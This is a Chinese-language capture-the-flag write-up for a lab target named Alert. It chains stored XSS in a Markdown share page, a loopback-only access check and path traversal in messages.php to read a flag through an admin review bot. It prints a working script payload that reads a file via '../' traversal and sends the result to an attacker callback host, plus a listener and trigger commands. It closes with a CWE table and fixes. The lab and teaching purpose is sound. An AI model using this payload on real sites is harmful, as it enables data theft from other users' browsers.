# Alert：Markdown 文档分享中的存储型 XSS 与目录遍历

## 信息收集

打开靶机的 HTTP 服务（8080/TCP）：

```bash
export TARGET="http://<靶机IP>:8080"
curl -i "$TARGET/"
curl -i "$TARGET/index.php?page=contact"
```

首页是 Markdown Visualizer，允许选择本地的 Markdown 文件进行在线预览。页面顶部还有 About 和 Contact 两个入口。Contact 页面的说明特别值得注意：团队的审阅者会检查用户提交的消息。

Contact 页面提到团队会定期查看访客的消息。如果 Markdown 文档可以通过链接分享，那么就可以把文档地址发给审阅者。先看看上传后能得到什么。

## 1. 观察文档上传与分享

先创建一份普通 Markdown 文档，确认上传功能和分享页面的正常行为：

~~~bash
$ printf '# Review note\n\nThis is a normal Markdown document.\n' > note.md
$ curl -sS -F 'file=@note.md;type=text/markdown' "$TARGET/visualizer.php" -o preview.html
$ grep -oE '/visualizer\.php\?link_share=[a-zA-Z0-9_.-]+\.md' preview.html
~~~

上传处理程序会将文件保存到 uploads 目录，并生成随机文件名。预览页面会显示带有 link_share 参数的分享地址。保存这个路径：

~~~bash
$ export SHARE_PATH="$(grep -oE '/visualizer\.php\?link_share=[a-zA-Z0-9_.-]+\.md' preview.html | head -n 1)"
$ printf '%s\n' "$SHARE_PATH"
$ curl -i "$TARGET$SHARE_PATH"
~~~

重新打开分享地址，检查是否能够看到原文。此时已经确定分享依赖服务端保存的 Markdown 文件，而非上传者本地浏览器的状态。

Markdown 的预览结果是 HTML。如果渲染器保留文档中的脚本，打开分享链接的浏览器就可能执行它。Contact 表单恰好允许将这个链接提交给站点审阅者。

## 2. 消息审阅与访问控制

Contact 表单的邮箱和消息字段提交给 `contact.php`。再检查本题的消息读取入口 `/messages.php`：

```bash
curl -i "$TARGET/messages.php"
```

返回 HTTP 403 Forbidden。外部访客无法直接读取消息。如果站点只允许本机访问这个页面，那么由站点审阅者打开的 Markdown 文档是否能访问它？

## 3. 复现已验证的浏览器利用链

### 接收浏览器测试结果

管理员 Chromium 在靶机容器内运行。要接收浏览器读取到的内容，需要准备一个从靶机网络可达的 HTTP 接收端。优先使用攻击沙箱在 Lab VPN/内网中的地址，不要使用无法从靶机访问的本地回环地址。

~~~bash
$ ip -4 addr show tun0
~~~

如果环境使用其他 VPN 接口，使用该接口地址；也可以通过到目标的路由查看攻击端出接口：

~~~bash
$ ip route get <TARGET_IP>
~~~

先在运行监听程序的终端中设置攻击沙箱在 Lab VPN/内网中可达的地址。不要使用公网地址，也不要绑定到 0.0.0.0；下面的监听程序只绑定到这个内网 IP，并仅接受 /browser-proof 路径：

~~~bash
$ export CALLBACK_IP="<ATTACKBOX_VPN_IP>"
~~~

~~~bash
$ cat > listener.py <<'PY'
import os
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlsplit, parse_qs

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlsplit(self.path)
        values = parse_qs(parsed.query)
        if parsed.path == "/browser-proof":
            value = values.get("flag", [""])[0]
            print("Browser callback:", value, flush=True)
        self.send_response(204)
        self.end_headers()

    def log_message(self, *_):
        pass

HTTPServer((os.environ["CALLBACK_IP"], 9090), Handler).serve_forever()
PY
$ python3 listener.py
~~~

如果上传与 Contact 请求在另一个终端执行，也在该终端设置相同的 CALLBACK_IP：

~~~bash
$ export CALLBACK_IP="<ATTACKBOX_VPN_IP>"
~~~

确保靶机能够通过 Lab VPN/内网路由访问该 IP 的 9090/TCP，并由 ACL/主机防火墙限制来源；不要在公网接口开放此监听端口。

### 上传测试文档

创建包含原始 HTML 的 Markdown 文档。脚本在打开分享页面的浏览器中请求 messages.php，再把响应中的 Flag 发送到攻击沙箱的接收端：

~~~bash
$ cat > xss.md <<'MD'
# Shared review document

<script>
fetch("/messages.php?file=../../../opt/alert/private/web-flag.txt")
  .then(response => response.text())
  .then(body => {
    const match = body.match(/TTP\{[a-z2-7]{16}\}/);
    if (match) {
      fetch("http://CALLBACK_IP:9090/browser-proof?flag=" + encodeURIComponent(match[0]));
    }
  });
</script>
MD
$ sed -i "s/CALLBACK_IP/$CALLBACK_IP/g" xss.md
$ curl -sS -F 'file=@xss.md;type=text/markdown' "$TARGET/visualizer.php" -o xss-preview.html
$ export SHARE_PATH="$(grep -oE '/visualizer\.php\?link_share=[a-zA-Z0-9_.-]+\.md' xss-preview.html | head -n 1)"
$ printf '%s\n' "$SHARE_PATH"
$ curl -i "$TARGET$SHARE_PATH"
~~~

这里的关键不是 Markdown 语法本身，而是渲染器允许原始 HTML 进入页面。脚本只有在真实浏览器中打开分享页面时才会执行。普通 curl 请求只能取得 HTML，不能代替浏览器执行 JavaScript。

### 通过正常业务触发审阅

Contact 表单会将消息保存到靶机的 messages 目录，并向本地队列写入审阅任务。Bot 从消息中识别受支持的分享链接，再使用真实 Chromium 打开该分享页面。

提交包含分享地址的消息：

~~~bash
$ curl -i -X POST "$TARGET/contact.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'email=reviewer@example.com' \
  --data-urlencode "message=Please review http://alert.htb$SHARE_PATH"
~~~

Contact 处理程序成功时返回 HTTP 303，位置为 `/index.php?page=contact&status=sent`。E2E 验证了跳转后出现消息已接收的确认信息。这里的 alert.htb 是 Bot 链接识别规则接受的主机名；Bot 实际打开时只提取 URL 的路径和查询参数，再访问靶机内部的 127.0.0.1:8080，因此不要求攻击沙箱解析该主机名。

等待管理员审阅。Bot 每秒检查队列，打开分享页面后，页面脚本会在管理员浏览器上下文中执行。

### 验证目录边界

messages.php 的访问控制只检查 HTTP 请求的 REMOTE_ADDR 是否为 127.0.0.1 或 ::1。普通玩家的直接请求来自 VPN/容器网络地址，因此得到 403；管理员 Chromium 由靶机本地启动，访问同一服务时连接到 127.0.0.1，能够通过这项检查。

通过检查后，messages.php 将 file 参数直接拼接到消息目录，再调用 file_get_contents。程序没有规范化路径或限制最终文件必须位于消息目录，因此相对路径中的 ../ 可以越过原目录并读取 Web Flag 文件。

这两个缺陷承担不同职责：Stored XSS 让攻击者控制管理员浏览器中的脚本；Loopback 检查提供了访问位置限制；Path Traversal 则突破消息目录的文件范围。管理员浏览器把读取结果发送到攻击者控制的接收端，完成数据回传。

本题的 Web Flag 位于受保护的文件中。这里读取的是该指定文件，而不是其他用户的资料。

## 4. 实际测试结果

在接收端收到浏览器回传的数据后，检查其中的 Web Flag。验收记录确认回传值与实例 Flag 一致：

```text
[1/7] Public site and loopback-only message reader
[2/7] Upload Markdown containing active HTML
[3/7] Verify the stored Markdown share page
[4/7] Submit the share URL through the real Contact workflow
[5/7] Wait for target-local Chromium to execute XSS and read the real Flag
[6/7] Confirm the callback contained the exact instance Flag
PASS: stored XSS -> admin Chromium -> loopback traversal -> exact Web Flag
[7/7] Stop callback server
```

复现时提交本次实例实际回传的 Web Flag，不使用固定答案。该链路的安全影响是在未认证外部访客的控制下，通过后台浏览器间接读取指定的受保护文件。至此取得 Web Flag。

## 5. 漏洞分析及修复建议

| 发现 | 受影响的安全边界 | 修复措施 |
| --- | --- | --- |
| 存储型 XSS（CWE-79） | 不可信 Markdown 内容进入其他访问者的浏览器 | 净化渲染后的 HTML，或禁用不受信任的活动内容 |
| 仅依赖回环来源的访问控制 | 网络位置被错误地视为请求者的身份 | 对内部接口执行主体与对象级授权，隔离文档审阅和敏感服务 |
| 目录遍历（CWE-22） | 读取文件时没有限制最终路径 | 使用消息 ID 映射文件并执行目录边界及权限检查 |

三个问题共同造成已验证的机密性影响。修复后应分别验证正常 Markdown 预览和分享功能不受影响、活动 HTML 不能执行、未授权请求不能访问消息、异常文件名不能越出允许目录，并重新执行完整隔离验收。

